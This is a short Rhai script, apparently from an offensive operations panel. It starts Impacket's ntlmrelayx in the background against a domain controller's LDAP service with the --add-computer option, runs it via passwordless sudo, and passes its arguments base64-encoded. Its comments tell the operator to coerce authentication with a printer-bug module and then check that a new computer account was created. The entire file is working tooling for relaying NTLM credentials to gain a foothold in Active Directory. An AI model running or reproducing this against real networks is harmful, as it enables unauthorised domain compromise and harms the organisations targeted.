// relay_ldap_start.rhai - detached ntlmrelayx against LDAP with --add-computer.
// args: panel dc name password [listen_port] [extra ntlmrelayx flags csv]
// Then trigger an incoming auth (coerce_printerbug toward the listener).
// Use relay_status to confirm the computer account was created.

let venv = "./data/ad_bridge";
let dc = args[1];
let cname = args[2];
let cpass = args[3];
let lport = "445";
if args.len() > 4 && args[4] != "" { lport = args[4]; }
let extra = "";
if args.len() > 5 { extra = args[5]; }
if dc == "" || cname == "" || cpass == "" {
    return "ERROR usage: relay_ldap_start panel dc name password [port] [extra]";
}
let b64_venv = internal_base64_encode(venv);
let b64_dc = internal_base64_encode(dc);
let b64_cname = internal_base64_encode(cname);
let b64_cpass = internal_base64_encode(cpass);
let b64_lport = internal_base64_encode(lport);
let b64_extra = internal_base64_encode(extra);

let code = "import base64 as _b64\n" + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n" + "import sys, os, glob, subprocess, time\nvenv, dc, cname, cpass, lport, extra = " + "_b64d(\"" + b64_venv + "\")" + ", " + "_b64d(\"" + b64_dc + "\")" + ", " + "_b64d(\"" + b64_cname + "\")" + ", " + "_b64d(\"" + b64_cpass + "\")" + ", " + "_b64d(\"" + b64_lport + "\")" + ", " + "_b64d(\"" + b64_extra + "\")" + "\nex = glob.glob(os.path.join(venv, 'bin', 'ntlmrelayx.py'))\nif not ex:\n    print('RELAY_ERR ntlmrelayx.py not found - run ad_bridge_setup'); sys.exit(0)\nrid = 'relay%s' % int(time.time())\nlogf = os.path.join(venv, rid + '.log')\npidf = os.path.join(venv, rid + '.pid')\ncmd = ['sudo', '-n', os.path.join(venv, 'bin', 'python'), ex[0], '-t', 'ldap://' + dc,\n       '--no-dump', '--no-da', '--no-acl', '--add-computer', cname, cpass, '-smb2support',\n       '-of', logf, '--output-file', logf]\nfor kv in [x for x in extra.split(',') if x]:\n    if '=' in kv:\n        k, v = kv.split('=', 1); cmd += ['--' + k, v]\n    else:\n        cmd += ['--' + kv]\nlf = open(logf, 'w')\np = subprocess.Popen(cmd, stdout=lf, stderr=subprocess.STDOUT, start_new_session=True)\nopen(pidf, 'w').write(str(p.pid))\nprint('RELAY_OK id=' + rid + ' pid=' + str(p.pid) + ' log=' + logf)\n";
return internal_python_in_venv(venv, code);
